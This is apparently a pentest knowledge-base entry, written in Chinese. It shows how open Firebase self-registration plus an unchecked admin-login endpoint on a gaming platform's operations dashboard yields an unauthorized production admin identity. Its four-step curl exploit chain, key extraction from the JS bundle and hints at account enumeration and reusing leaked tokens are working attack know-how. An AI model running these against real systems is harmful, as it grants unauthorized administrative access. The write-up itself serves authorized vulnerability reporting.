# RGS 运营后台：Firebase 开放自助注册 → 自动创建生产管理员身份

## 适用面 / 判据速览
- 组件特征：前端 `dashboard.<env>.rgs.<domain>` 为 React SPA（`/js/app.<hash>.js`），后端 `api.<env>.rgs.<domain>`，路由形如 `/platforms/<platformCode>/admins/...`
- 身份源：Firebase / Google Identity Platform 项目 `rgs-dashboard-production`
- 核心缺陷：`accounts:signUp` 在生产开放（未限制注册）+ `/platforms/{code}/admins/login` 不做邀请/白名单/邮箱验证校验 → 任意自建 Firebase 用户被自动落库为该平台 admin
- 得到什么：一个有效的生产后台管理员身份（adminId + 外部身份映射），**初始权限为空**，读路由 403
- 没得到什么：真实玩家数据（权限墙在服务端生效）；若想继续，只能验证角色/权限分配入口是否可被未授权/越权调用

## 前置条件
1. 后台 bundle 中泄露的 Firebase Web API key（公开客户端标识，非机密）：
   ```
   curl -s https://dashboard.<env>.rgs.<domain>/js/app.<hash>.js | grep -oE 'AIza[0-9A-Za-z_-]{35}' | head -1
   ```
2. 该项目 email/password 自助注册处于开启状态（signUp 返回 200 而非 `ADMIN_ONLY_OPERATION`）
3. 一个自建测试邮箱（不要求邮箱已验证）

## 复现链（四发）

### ① 生产身份域开放自助注册
```bash
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<WEB_API_KEY>" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<自建邮箱>","password":"<强口令>","returnSecureToken":true}'
```
成功回显（关键字段）：
```json
{"kind":"identitytoolkit#SignupNewUserResponse",
 "idToken":"eyJhbGciOiJSUzI1NiIs...",
 "localId":"<FIREBASE_UID>",
 "email":"<自建邮箱>"}
```
判据：`iss` 为 `https://securetoken.google.com/rgs-dashboard-production` 即确认打的是运营后台的身份域，不是玩家端。

### ② 后端零校验自动建号
```bash
curl -s -X POST "https://api.<env>.rgs.<domain>/platforms/<platformCode>/admins/login" \
  -H "Authorization: Bearer <idToken>" \
  -H 'Content-Type: application/json' \
  -d '{}'
```
成功回显（实测）：
```json
{"platformCode":"peakplay",
 "externalAdminId":"<FIREBASE_UID>",
 "adminId":"01a1bfe4-121a-76e5-81fa-fa11a8d6fc29",
 "email":"<自建邮箱>",
 "emailVerified":false,
 "createdAt":"2026-11-09T10:39:17.531Z"}
```
判据：200 且返回 `adminId`（服务端 UUID）既是"该 Firebase 用户不存在对应 admin"时的自动创建结果，也是"身份打通"的铁证。`emailVerified:false` 证明连邮箱验证都不要求。

### ③ 回读自身权限（确认初始为 0）
```bash
curl -s "https://api.<env>.rgs.<domain>/platforms/<platformCode>/admins/<adminId>/permissions" \
  -H "Authorization: Bearer <idToken>"
# → 200 []
```

### ④ 权限墙基线（确认未越权，避免误报"管理员可读数据"）
```bash
for p in bets admin/users roles platformTransactions reports/games; do
  curl -s -o /dev/null -w "%{http_code} $p\n" \
    "https://api.<env>.rgs.<domain>/platforms/<platformCode>/$p" \
    -H "Authorization: Bearer <idToken>"
done
# → 403 {"message":"Forbidden"}（实测 17 条读路由全部 403）
```

## 影响定级口径（避免夸大）
- 成立：**生产运营后台的未授权管理员身份获取**（auth-bypass，high）。原因是它把"必须被邀请"的准入条件完全抹平，且该身份在后台是合法实体（可被后续授权流程引用）。
- 未成立：**不构成越权读数据**。实测 `[]` 权限 + 全读路由 403，本轮未触碰真实玩家/下注数据。
- 待验：`POST /roleAssignments`、`POST /roles`、`PUT /roles/{id}` 等角色分配入口存在，若任一入口对该零权限身份可用，则为纵向提权 → critical。此为后续方向，需单独授权后再打。

## 失败/阴性常见原因
| 现象 | 含义 | 处理 |
|---|---|---|
| signUp → 400 `ADMIN_ONLY_OPERATION` | 该 Firebase 项目已关闭自助注册（同族 operator 项目 `scion-firebase-prod-operators` 就是这种） | 此路线直接判死，转去别处找已泄露的 idToken / refreshToken |
| signUp → 400 `EMAIL_EXISTS` | 该邮箱已被注册（并非注册关闭），也可能是**账号枚举 oracle** | 换自建邮箱；注意重复注册会干扰判据 |
| signUp → 400 `API_KEY_INVALID` / `PROJECT_NUMBER_MISMATCH` | bundle 里的 key 不属于此项目或已轮转 | 重新从最新 bundle 提取 key |
| admins/login → 401 `Invalid token` | idToken 过期（1h）或来自别的 Firebase 项目 | 用 returnSecureToken 立即续用，或 refresh_token 换新 |
| admins/login → 403 | 该平台已存在该身份的禁用记录，或平台码错误 | 核对 platformCode（bundle 里的路由片段） |
| permissions → 403 而非 `[]` | 鉴权层未把该身份当 admin，建号未真正落库 | 检查 admins/login 是否返回了 adminId |

## 与相邻结论的关系
- 玩家端 `scion-firebase-prod-players` 也是开放注册，但那条走 `/player/session/authconfig` + `/player/account/register`，拿的是**玩家**会话（见 kb:707 / kb:706 / kb:713）。
- operator 域名 `scion-firebase-prod-operators` 的注册是**关闭**的（kb:871 / kb:879），不要混淆。
- 本条是第三条独立的身份域：`rgs-dashboard-production`，且后端 `rgs` 侧比玩家端多了"任意登录即建 admin 记录"这一步，攻击者不需要注册玩家、不需要 KYC。

## 清理
自建的 Firebase 用户与自动生成的 admin 记录若影响环境，应由授权方删除；测试邮箱统一用 `@example.com` 便于识别。
